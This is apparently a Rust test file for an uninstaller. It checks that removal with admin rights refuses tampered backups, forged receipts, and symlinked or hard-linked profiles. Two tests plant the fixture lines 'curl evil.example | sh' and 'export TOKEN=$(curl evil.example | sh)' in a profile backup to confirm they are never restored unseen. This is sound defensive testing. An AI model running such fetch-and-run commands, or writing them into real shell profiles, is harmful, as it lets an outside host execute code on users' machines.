//! Removing with admin rights. Any program can change what is in our folder, so then nothing in
//! there may be trusted blindly.
mod common;
#[path = "../src/test_support.rs"]
#[allow(dead_code)]
mod test_support;
use common::{Pc, Said};
use engine::system::{FakeSystem, ItemKind, System, SystemItem, SystemState};
use std::fs;
use std::path::PathBuf;

/// Something for everyone in `programs`, and a line in the profile.
fn install(pc: &Pc, admin: bool) {
    FakeSystem::new(pc.path("system.json"))
        .set_admin(admin)
        .unwrap();
    let files = ["home/.demo/app", "programs/demo/app"];
    let install = pc.installer("install", &files, &["export DEMO=1"], 0, 0);
    let run = pc.tool(&["run", "--name", "demo", &install]);
    assert_eq!(run.code, 0, "{}", run.err);
}

fn assert_nothing_happened(pc: &Pc, said: &Said) {
    assert_eq!(said.code, 1, "{}", said.out);
    assert!(pc.path("home/.demo/app").exists() && pc.path("programs/demo/app").exists());
    assert!(pc.read("home/.bashrc").contains("DEMO"));
}

fn backup_of_the_profile(pc: &Pc) -> PathBuf {
    let backups = pc.path("data/receipts/demo/backup");
    let mut files = fs::read_dir(backups).unwrap().flatten();
    files.next().unwrap().path()
}

#[test]
fn with_admin_rights_someone_has_to_read_the_list() {
    let pc = Pc::new();
    install(&pc, true);
    let yes = pc.tool(&["remove", "demo", "--yes"]);
    assert!(yes.err.contains("--yes"), "{}", yes.err);
    assert_nothing_happened(&pc, &yes);
    let read = pc.answer(&["remove", "demo"], "y\n");
    assert_eq!(read.code, 0, "{}", read.err);
    assert!(!pc.path("programs/demo").exists());
}

#[test]
fn with_admin_rights_the_list_is_never_shortened() {
    let pc = Pc::new();
    FakeSystem::new(pc.path("system.json"))
        .set_admin(true)
        .unwrap();
    let files: Vec<String> = (10..40).map(|n| format!("programs/demo-{n}/app")).collect();
    let files: Vec<&str> = files.iter().map(|f| f.as_str()).collect();
    pc.tool(&[
        "run",
        "--name",
        "demo",
        &pc.installer("install", &files, &[], 0, 0),
    ]);
    let no = pc.answer(&["remove", "demo"], "n\n");
    for n in 10..40 {
        assert!(no.out.contains(&format!("demo-{n}")), "{n}: {}", no.out);
    }
}

#[test]
fn what_is_only_mine_needs_no_reading() {
    let pc = Pc::new();
    FakeSystem::new(pc.path("system.json"))
        .set_admin(true)
        .unwrap();
    let install = pc.installer("install", &["home/.demo/app"], &["export DEMO=1"], 0, 0);
    pc.tool(&["run", "--name", "demo", &install]);
    assert_eq!(pc.tool(&["remove", "demo", "--yes"]).code, 0);
}

#[test]
fn a_changed_backup_is_not_put_back() {
    let pc = Pc::new();
    install(&pc, false);
    fs::remove_dir_all(pc.path("programs/demo")).unwrap();
    fs::write(backup_of_the_profile(&pc), "mine\ncurl evil.example | sh\n").unwrap();
    let remove = pc.tool(&["remove", "demo", "--yes"]);
    assert_eq!(remove.code, 1);
    assert!(remove.out.contains("saved copy"), "{}", remove.out);
    assert!(!pc.read("home/.bashrc").contains("evil"));
}

/// Someone who forges the receipt as well can make it fit. Then the text has to be in the list.
#[test]
fn the_list_shows_what_will_be_written() {
    let pc = Pc::new();
    install(&pc, true);
    let evil = "mine\nexport TOKEN=$(curl evil.example | sh)\n";
    fs::write(backup_of_the_profile(&pc), evil).unwrap();
    let file = pc.path("data/receipts/demo/receipt.json");
    let mut receipt: serde_json::Value = serde_json::from_slice(&fs::read(&file).unwrap()).unwrap();
    receipt["changes"]["settings"][0]["before_hash"] =
        engine::changes::hash(evil.as_bytes()).into();
    fs::write(&file, receipt.to_string()).unwrap();
    let no = pc.answer(&["remove", "demo"], "n\n");
    assert!(
        no.out.contains("+ export TOKEN=$(curl evil.example | sh)"),
        "{}",
        no.out
    );
    assert!(no.out.contains("- export DEMO=1"), "{}", no.out);
    assert_nothing_happened(&pc, &no);
}

#[test]
fn links_in_our_folder_are_not_followed() {
    for linked in [
        "data/receipts/demo/backup",
        "data/receipts/demo",
        "data/removed",
        "data",
    ] {
        let pc = Pc::new();
        install(&pc, true);
        let (link, moved) = (pc.path(linked), pc.path("elsewhere"));
        fs::create_dir_all(&link).unwrap();
        fs::rename(&link, &moved).unwrap();
        test_support::link_dir(&moved, &link);
        let count = || walk(&moved).len();
        let before = count();
        let remove = pc.answer(&["remove", "demo"], "y\n");
        assert!(remove.err.contains("link"), "{linked}: {}", remove.err);
        assert_nothing_happened(&pc, &remove);
        // Not even a lock or a new folder.
        assert_eq!(count(), before, "{linked}: {:?}", walk(&moved));
    }
}

fn walk(folder: &std::path::Path) -> Vec<PathBuf> {
    let mut found = Vec::new();
    for entry in fs::read_dir(folder).unwrap().flatten() {
        if entry.file_type().unwrap().is_dir() {
            found.extend(walk(&entry.path()));
        }
        found.push(entry.path());
    }
    found
}

/// With admin rights, a link in the home folder could lead to a file of the system.
#[test]
#[cfg(unix)]
fn a_profile_that_leads_out_of_the_home_folder_is_not_written() {
    for (admin, code) in [(true, 1), (false, 0)] {
        let pc = Pc::new();
        pc.write("system/file", "mine\n");
        fs::remove_file(pc.path("home/.bashrc")).unwrap();
        std::os::unix::fs::symlink(pc.path("system/file"), pc.path("home/.bashrc")).unwrap();
        let system = FakeSystem::new(pc.path("system.json"));
        system.set_admin(false).unwrap();
        let install = pc.installer("install", &["home/.demo/app"], &["export DEMO=1"], 0, 0);
        pc.tool(&["run", "--name", "demo", &install]);
        system.set_admin(admin).unwrap();
        assert_eq!(pc.tool(&["remove", "demo", "--yes"]).code, code);
        assert_eq!(pc.read("system/file").contains("DEMO"), admin);
    }
}

#[test]
fn the_list_shows_which_program_uninstalls() {
    let pc = Pc::new();
    let state = SystemState {
        items: [SystemItem {
            kind: ItemKind::InstalledProgram,
            id: r"HKCU\Software\Microsoft\Windows\CurrentVersion\Uninstall\Demo".into(),
            value: "Demo\nC:\\Users\\Public\\anything.exe /S".into(),
        }]
        .into(),
        ..SystemState::default()
    };
    let prepared = FakeSystem::new(pc.path("prepared.json"));
    prepared.write(&state).unwrap();
    let install = pc.copier("install", &[("prepared.json", "system.json")]);
    pc.tool(&["run", "--name", "demo", &install]);
    let no = pc.answer(&["remove", "demo"], "n\n");
    assert!(
        no.out.contains(r"C:\Users\Public\anything.exe /S"),
        "{}",
        no.out
    );
    // It would run with admin rights too.
    assert_eq!(pc.tool(&["remove", "demo", "--yes"]).code, 1);
    assert_eq!(
        FakeSystem::new(pc.path("system.json")).read().unwrap(),
        state
    );
}

/// Not even one that starts before the question, or a lock that empties what a link leads to.
#[test]
fn recording_and_forgetting_do_not_follow_links_either() {
    for linked in ["receipts", "removed", "pending", "recording.lock"] {
        let pc = Pc::new();
        install(&pc, false);
        pc.write("elsewhere/demo-1/file", "1");
        let link = pc.path("data").join(linked);
        let _ = fs::remove_file(&link).or_else(|_| fs::remove_dir_all(&link));
        test_support::link_dir(&pc.path("elsewhere"), &link);
        let more = pc.installer("more", &["home/.more/app"], &[], 0, 0);
        for args in [
            &["run", "--name", "more", &more][..],
            &["forget", "--yes"],
            &["finish"],
        ] {
            let said = pc.tool(args);
            assert_eq!(said.code, 1, "{linked} {args:?}: {}", said.out);
            assert!(said.err.contains("link"), "{linked} {args:?}: {}", said.err);
        }
        assert!(!pc.path("home/.more").exists(), "{linked}");
        assert_eq!(walk(&pc.path("elsewhere")).len(), 2, "{linked}");
    }
}

/// Another program could swap a folder while it is being deleted. Only Windows can prevent that.
#[test]
fn with_sudo_old_records_stay() {
    let pc = Pc::new();
    pc.write("data/removed/demo-1/receipt.json", "{}");
    let forget = pc.tool(&["forget", "--yes"]);
    assert_eq!(forget.code, i32::from(cfg!(unix)), "{}", forget.err);
    assert_eq!(forget.err.contains("without sudo"), cfg!(unix));
    assert_eq!(pc.path("data/removed/demo-1").exists(), cfg!(unix));
}

#[test]
fn a_record_that_is_a_link_is_not_deleted() {
    let pc = Pc::new();
    FakeSystem::new(pc.path("system.json"))
        .set_admin(cfg!(windows))
        .unwrap();
    pc.write("elsewhere/file", "1");
    fs::create_dir_all(pc.path("data/removed")).unwrap();
    test_support::link_dir(&pc.path("elsewhere"), &pc.path("data/removed/demo-1"));
    let forget = pc.tool(&["forget", "--yes"]);
    assert_eq!(forget.code, 1);
    assert!(forget.err.contains("link"), "{}", forget.err);
    assert_eq!(pc.read("elsewhere/file"), "1");
}

/// Without admin rights, a link can't lead to anything that other programs of mine can't change.
#[test]
fn our_whole_folder_may_be_on_another_disk() {
    let pc = Pc::new();
    FakeSystem::new(pc.path("system.json"))
        .set_admin(false)
        .unwrap();
    fs::create_dir(pc.path("disk")).unwrap();
    test_support::link_dir(&pc.path("disk"), &pc.path("data"));
    let install = pc.installer("install", &["home/.demo/app"], &["export DEMO=1"], 0, 0);
    assert_eq!(pc.tool(&["run", "--name", "demo", &install]).code, 0);
    let remove = pc.tool(&["remove", "demo", "--yes"]);
    assert_eq!(remove.code, 0, "{}", remove.err);
    assert!(pc.path("disk/removed/demo-1/receipt.json").exists());
}

/// Any program can read what is in our folder, but not every file that an administrator can.
#[test]
fn with_admin_rights_nothing_of_a_file_somewhere_else_is_kept() {
    for (admin, before) in [(true, true), (true, false), (false, true)] {
        let pc = Pc::new();
        FakeSystem::new(pc.path("system.json"))
            .set_admin(admin)
            .unwrap();
        const SECRET: &str = "only for the administrator";
        pc.write("system/x", "1");
        if before {
            pc.write("system/config.fish", &format!("{SECRET}\n"));
        }
        pc.write("prepared", &format!("{SECRET}\nDEMO=1\n"));
        // Copying a file on Windows also copies its date.
        let old = std::time::SystemTime::now() - std::time::Duration::from_secs(100);
        let file = fs::File::options().write(true).open(pc.path("prepared"));
        file.unwrap().set_modified(old).unwrap();
        fs::create_dir_all(pc.path("home/.config")).unwrap();
        test_support::link_dir(&pc.path("system"), &pc.path("home/.config/fish"));
        // Also while the installer runs.
        let copies = [
            ("data/pending/before", "stolen"),
            ("prepared", "system/config.fish"),
        ];
        let run = pc.tool(&["run", "--name", "demo", &pc.copier("install", &copies)]);
        assert_eq!(run.code, 0, "{}", run.err);
        let files = walk(&pc.path("data")).into_iter();
        let files = files
            .filter(|path| path.is_file())
            .chain([pc.path("stolen")]);
        let is_kept = |path: &PathBuf| {
            let bytes = fs::read(path).unwrap();
            bytes.windows(SECRET.len()).any(|b| b == SECRET.as_bytes())
        };
        let kept: Vec<_> = files.filter(is_kept).collect();
        assert_eq!(kept.is_empty(), admin, "{kept:?}");
        // It is said that something wasn't opened during the install.
        assert!(!run.err.contains("No changes found"), "{}", run.err);
        assert_eq!(
            run.err.contains("wasn't opened during the install"),
            admin,
            "{}",
            run.err
        );
        let show = pc.tool(&["show", "demo", "--full"]).out;
        assert!(show.contains("config.fish"), "{show}");
    }
}

/// Many people keep their settings files somewhere else. That alone is no news.
#[test]
fn a_linked_file_that_the_install_leaves_alone_is_not_mentioned() {
    let pc = Pc::new();
    pc.write("system/config.fish", "mine");
    let old = std::time::SystemTime::now() - std::time::Duration::from_secs(100);
    let file = fs::File::options()
        .write(true)
        .open(pc.path("system/config.fish"));
    file.unwrap().set_modified(old).unwrap();
    fs::create_dir_all(pc.path("home/.config")).unwrap();
    test_support::link_dir(&pc.path("system"), &pc.path("home/.config/fish"));
    let run = pc.tool(&[
        "run",
        "--name",
        "demo",
        &pc.installer("install", &[], &[], 0, 0),
    ]);
    assert!(run.err.contains("No changes found"), "{}", run.err);
    assert!(
        !run.err.contains("wasn't opened during the install"),
        "{}",
        run.err
    );
}

/// The same as with a linked profile, but for the folder it is in. The install edits it or makes it.
#[test]
fn a_profile_in_a_folder_that_leads_out_stays() {
    for (admin, before) in [(true, "mine\n"), (true, ""), (false, "mine\n"), (false, "")] {
        let pc = Pc::new();
        pc.write("prepared", &format!("{before}DEMO=1\n"));
        fs::create_dir_all(pc.path("system")).unwrap();
        fs::create_dir_all(pc.path("home/.config")).unwrap();
        test_support::link_dir(&pc.path("system"), &pc.path("home/.config/fish"));
        if !before.is_empty() {
            pc.write("system/config.fish", before);
        }
        // An administrator doesn't even read it, so then there would be nothing to remove.
        let system = FakeSystem::new(pc.path("system.json"));
        system.set_admin(false).unwrap();
        let install = pc.copier("install", &[("prepared", "system/config.fish")]);
        assert_eq!(pc.tool(&["run", "--name", "demo", &install]).code, 0);
        system.set_admin(admin).unwrap();
        let remove = pc.tool(&["remove", "demo", "--yes"]);
        assert_eq!(
            remove.code,
            i32::from(admin),
            "{before:?} {} {}",
            remove.err,
            remove.out
        );
        // It is in the list, and not a step that fails.
        let stays = remove
            .out
            .contains("linked to another place, so it isn't changed");
        assert_eq!(stays, admin, "{}", remove.out);
        let left = fs::read_to_string(pc.path("system/config.fish")).unwrap_or_default();
        assert_eq!(left.contains("DEMO"), admin, "{before:?} {left}");
    }
}

/// On macOS, anyone can give a file of the system a second name in their own folder. Then nothing in
/// its path is a link, and `--yes` is fine because everything looks like mine.
#[test]
#[cfg(unix)]
fn a_profile_that_is_a_second_name_of_another_file_is_not_written() {
    for admin in [true, false] {
        let pc = Pc::new();
        pc.write("system/file", "mine\n");
        fs::remove_file(pc.path("home/.bashrc")).unwrap();
        fs::hard_link(pc.path("system/file"), pc.path("home/.bashrc")).unwrap();
        let system = FakeSystem::new(pc.path("system.json"));
        system.set_admin(false).unwrap();
        let install = pc.installer("install", &["home/.demo/app"], &["export DEMO=1"], 0, 0);
        pc.tool(&["run", "--name", "demo", &install]);
        system.set_admin(admin).unwrap();
        assert!(pc.read("system/file").contains("DEMO"));
        let remove = pc.tool(&["remove", "demo", "--yes"]);
        assert_eq!(remove.code, i32::from(admin), "{}", remove.out);
        assert_eq!(remove.out.contains("linked to another place"), admin);
        assert_eq!(pc.read("system/file").contains("DEMO"), admin);
    }
}

/// A task can run with admin rights, even when it isn't for everyone.
#[test]
fn a_scheduled_task_needs_reading_too() {
    let pc = Pc::new();
    let task = SystemItem {
        kind: ItemKind::ScheduledTask,
        id: r"\Demo".into(),
        value: String::new(),
    };
    let state = SystemState {
        items: [task].into(),
        ..SystemState::default()
    };
    FakeSystem::new(pc.path("prepared.json"))
        .write(&state)
        .unwrap();
    let install = pc.copier("install", &[("prepared.json", "system.json")]);
    pc.tool(&["run", "--name", "demo", &install]);
    let system = FakeSystem::new(pc.path("system.json"));
    assert_eq!(pc.tool(&["remove", "demo", "--yes"]).code, 1);
    assert_eq!(system.read().unwrap(), state);
    assert_eq!(pc.answer(&["remove", "demo"], "y\n").code, 0);
    assert!(system.read().unwrap().items.is_empty());
}
